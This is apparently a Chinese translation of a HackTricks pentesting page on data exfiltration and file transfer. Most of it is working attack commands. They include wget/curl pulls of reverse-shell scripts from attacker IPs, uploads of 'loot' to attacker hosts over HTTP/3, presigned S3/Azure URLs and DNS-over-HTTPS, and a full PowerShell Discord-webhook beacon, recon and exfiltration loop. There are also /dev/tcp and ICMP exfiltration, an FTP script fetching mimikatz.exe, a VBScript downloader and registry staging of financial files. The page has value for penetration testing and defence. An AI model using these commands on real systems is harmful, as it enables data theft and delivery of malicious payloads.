# <span class="translation-source-anchor" id="exfiltration"></span>数据外传

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> 如需查看将获取的数据暂存到 `C:\Users\Public`，再使用 Rclone 将其外传以伪装成合法备份的端到端示例，请参阅下文的操作流程。

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>可用于外传信息的常见白名单域名

查看 [https://lots-project.com/](https://lots-project.com/)，查找可被滥用的常见白名单域名

## <span class="translation-source-anchor" id="copypaste-base64"></span>复制\&粘贴 Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>上传文件

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**打印 GET 和 POST 请求（以及请求头）的 SimpleHttpServer**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Python 模块 [uploadserver](https://pypi.org/project/uploadserver/)：

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**HTTPS 服务器**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

如果出口流量控制针对传统 **TCP/443** 检查进行了调优，但对 **UDP/443** 较为宽松，那么强制使用 **HTTP/3** 可以使传输改走 **QUIC**，而不是基于 TCP 的 TLS。攻击者端点需要原生支持 HTTP/3（例如，已通过 `Alt-Svc: h3` 宣告支持 HTTP/3 的反向代理或上传端点）。

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

一篇 2025 年的研究论文（QUIC-Exfil）发现，与基于 TLS 或 DNS 的通道相比，QUIC 的加密标头和动态地址变化会使防火墙层面的数据外传检测更加困难。论文还展示了一种服务器首选地址方法，可将数据外传伪装成服务器端连接迁移。<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>预签名 / 委托式对象存储上传

当你能够生成或获取短期有效的 **签名 URL** 时，受害主机只需要一个普通的 HTTPS 客户端。这样就无需在主机上安装云 SDK 或配置长期有效的凭证。<sup>[[8]](#references)</sup> 这种方式也可以混入常见的对象存储流量中。

**Linux / macOS（AWS S3 预签名 `PUT`）**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell（AWS S3 预签名 `PUT`）**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**Azure Blob SAS URL**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

注意事项：
- 预签名 URL / SAS 令牌通常会限定 **路径**、**HTTP 方法**和**过期时间**。<sup>[[8]](#references)[[10]](#references)</sup>
- 对于 Azure Blob 的 `Put Blob` 操作，必须提供 `x-ms-blob-type: BlockBlob`。<sup>[[10]](#references)</sup>
- 这种方式适用于 `curl`、`Invoke-WebRequest`，或任何能够发起原始 HTTPS `PUT` 请求的自定义植入程序。

### goshs

[goshs](https://github.com/patrickhener/goshs) 是 `python3 -m http.server` 的单文件二进制替代工具。<sup>[[4]](#references)</sup>
它支持上传、下载、WebDAV、SFTP、SMB、TLS、身份验证、共享链接，以及带外协作功能（DNS、SMTP、NTLM 哈希捕获）。<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>用于 C2 和数据外传的 Webhook（Discord/Slack/Teams）

Webhook 是只写 HTTPS 端点，可接收 JSON 和可选的文件部分。通往受信任 SaaS 域名的请求通常会被放行，而且无需 OAuth/API 密钥，因此 Webhook 适合用于低门槛的信标通信和数据外传。<sup>[[5]](#references)[[6]](#references)</sup>

关键要点：
- 端点：Discord 使用 https://discord.com/api/webhooks/<id>/<token>
- 以 POST 方式发送 multipart/form-data，其中包含一个名为 payload_json、内容为 {"content":"..."} 的部分，以及可选的名为 file 的文件部分。
- 操作循环模式：定期发送信标 -> 侦察目录 -> 定向外传文件 -> 导出侦察结果 -> 休眠。HTTP 204 NoContent/200 OK 表示已送达。

PowerShell 概念验证（Discord）：

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

注意：
- 其他协作平台（Slack/Teams）也可以使用类似模式，通过各自的传入 Webhook 实现；需相应调整 URL 和 JSON 结构。
- 关于 Discord Desktop 缓存工件以及 Webhook/API 的恢复和数字取证与事件响应（DFIR），请参阅下方相关页面。<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>将注册表工件用作回传通道

当代码已经在构建或文档工作节点中执行，并且能够向包注册表进行身份验证时，注册表本身就可以成为回传通道。在 GemStuffer 示例中，一个载荷用获取到的响应文件构建了一个**新 gem**，并尝试通过 RubyGems 的 `/api/v1/gems` 推送它；另一个载荷则将获取到的响应写入 `README.md`，移除其 `.yardopts` 加载器，并尝试发布**同一 gem 的新版本**。这不同于安装时触发的钩子，并且需要有效的发布凭据和对外访问注册表的权限。<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

第二种变体将注册表的 **Webhook 配置用作存储**，而不是将其用作向外发送请求的回调。它用 zlib 压缩响应，使用 URL 安全的 Base64 编码，去掉填充字符，再将结果拆分成带编号的 URL 片段，每段最多 220 个字符。使用获准管理 Webhook 的密钥时，`POST /api/v1/web_hooks` 接受 `gem_name` 和 `url`；`GET /api/v1/web_hooks.json` 会列出该账户保存的 URL。带编号的片段加上结束标记，使获授权的读取者能够重建数据。示例中的 `example.com` 主机只是保存在值中的占位符，并不表明存在可用的 C2 端点或数据已成功送达。<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

对于最初的 [YARD `.yardopts` 执行路径](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds)，注册表通道只是代码执行后可能采用的一种方式。是否成功发出 `POST` 请求，或之后是否存在可读取的产物，都必须分别加以确认；引用的样本主要展示了发布和注册的尝试。<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>用于暂存和回传的 Windows 注册表值

在 Windows 主机上获得代码执行能力且有权限写入 HKLM 键后，可以将文件内容暂存于 `REG_SZ` 值中，而不是存放在单独的文件里。在所报告的工作流程中，PowerShell 根据扩展名和大小选取了最多 40 个文件，对其进行 Base64 编码，并将每个文件的原始路径和编码后的内容存储在 `HKLM:\SOFTWARE` 下带编号的值中。它还写入了一个计数值。这属于**本地暂存**，注册表本身并未将数据外传；该报告描述了另外执行的 SMB 复制和 HTTP 上传。<sup>[[15]](#references)</sup>

同一份报告还描述了一次独立的备份凭据获取尝试：该操作通过 DCOM/CIM 运行，并使用 Remote Registry 从 `HKLM\SOFTWARE\VC31` 回传结果。其结果尚不清楚。下面的简化示例展示的是财务文件暂存模式，而不是前述的回传路径。<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

值名是任意的。在这种模式中，计数器会在检查编码后的大小**之前**递增。据报告，该脚本还会抑制写入错误。因此，`FINCOUNT` 记录的是已考虑的文件数，不一定是已写入的值数；应检查哪些值实际存在。<sup>[[15]](#references)</sup> 关于另一种回传路径，请参阅 [Impacket WMI 输出检索](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval)。

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone（通过云/对象存储外传）

如今的操作人员通常会先**在本地暂存窃取的数据**，然后使用 [Rclone](https://rclone.org/) 让传输看起来像普通的备份或同步任务。一种实用的配置方式是：

1. 一个普通的远程存储配置（`s3`、`webdav`、`drive`、`mega`、……）
2. 一个 `crypt` 封装层，使**内容和文件名在客户端加密**
3. 如果服务提供商限制对象大小，或者希望使用更小的上传单元，可以选择添加一个 `chunker` 封装层

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

注意事项：
- `crypt` 可以同时加密文件内容和文件名。<sup>[[3]](#references)</sup>
- `chunker` 会自动拆分大文件，并在下载时将其重新组装。<sup>[[11]](#references)</sup>
- `rclone.conf` 以**混淆**形式存储 `crypt` 密钥，并不能提供可靠的静态数据保护。<sup>[[3]](#references)</sup> 对于短期操作，建议使用专用的临时配置，并在操作结束后将其删除。如果必须保留更长时间，优先使用加密配置处理方式（`RCLONE_CONFIG_PASS` / `--password-command`），而不是将未加密的 `rclone.conf` 留在磁盘上。<sup>[[11]](#references)</sup>
- 如果目标已在同步 **OneDrive**、**Google Drive** 或 **Dropbox**，将获取的文件复制到同步目录中，就可以利用已获准使用的客户端，而不必额外投放传输程序。

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>FTP 服务器（python）

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>FTP 服务器（NodeJS）

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>FTP 服务器（pure-ftp）

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>**Windows** 客户端

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali 作为服务器

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

或者**使用 samba** 创建一个 SMB 共享：

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) 是一种单二进制文件替代工具，可通过 SMB 提供文件服务，并捕获连接客户端的 NTLM 哈希。<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

攻击者必须运行 SSHd。

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

如果受害者启用了 SSH，攻击者就可以将受害者的一个目录挂载到攻击者的系统上。

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>从受害者主机下载文件

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>将文件上传到受害者设备

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

感谢 **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>基于 HTTPS 的 DNS（DoH）

如果传统的 UDP/53 DNS 流量容易引起注意或被阻断，但出站 HTTPS 流量普遍被允许，就可以将常见的 DNS 标签数据外传模式封装在向公共解析器发送的 **DoH** 请求中。确保每个标签的长度远低于 DNS 的 63 字节限制，并使用 Base32 等适用于 DNS 的字符集。

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

在 `exf.attacker.tld` 的权威 DNS 服务器上，按数字前缀对查询排序，并重建 Base32 数据流。这样，传输就会通过发往解析器的 HTTPS 进行，而不是使用传统的 UDP/53 DNS。<sup>[[2]](#references)</sup>

有关完整的双向 DNS 隧道工具（`iodine`、`dnscat2` 等），请参阅[隧道页面](tunneling-and-port-forwarding.md)。

## **SMTP**

如果你能向 SMTP 服务器发送数据，就可以用 Python 创建一个 SMTP 服务器来接收数据：

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) 可以快速启动一个 SMTP 服务器，在带外（OOB）数据外传场景中捕获电子邮件回调。<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

收到的电子邮件和回调会直接显示在终端输出中。
可以与 DNS 回调服务器结合使用，以实现完整的 OOB 覆盖：

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

在 XP 和 2003 中默认可用（在其他版本中，需要在安装时明确添加）

在 Kali 中，**启动 TFTP 服务器**：

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Python 中的 TFTP 服务器：**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

在 **victim** 上，连接到 Kali 服务器：

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

使用 PHP 单行命令下载文件：

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**受害者**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

`debug.exe` 程序不仅可以检查二进制文件，还**能够根据十六进制数据重建二进制文件**。这意味着，只要提供二进制文件的十六进制数据，`debug.exe` 就可以生成该二进制文件。不过，需要注意的是，debug.exe **只能组装最大为 64 kb 的文件**。<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

然后将文本复制并粘贴到 Windows shell 中，就会创建一个名为 nc.exe 的文件。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [向 Windows 传输文件](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google 公共 DNS - DNS-over-HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Rclone `crypt` 后端](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [将 Discord 用作 C2 及其留下的缓存证据](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Discord Webhooks – 执行 Webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Discord 取证套件（缓存解析器）](https://github.com/jwdfir/discord_cache_parser)
- [8] [使用预签名 URL 上传对象 - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil：利用 QUIC 的服务器首选地址功能实施数据外传攻击](https://arxiv.org/abs/2505.05292)
- [10] [上传 Blob（REST API）- Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Rclone 文档](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack – RubyGems 和 RubyDoc 调查](https://www.rubyhack.ai/)
- [13] [JFrog 安全研究 – GemStuffer 分析](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [RubyGems.org API – gem 和 webhook 方法](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender – 3AM 袭击欧洲学校](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)

{{#include ../banners/hacktricks-training.md}}
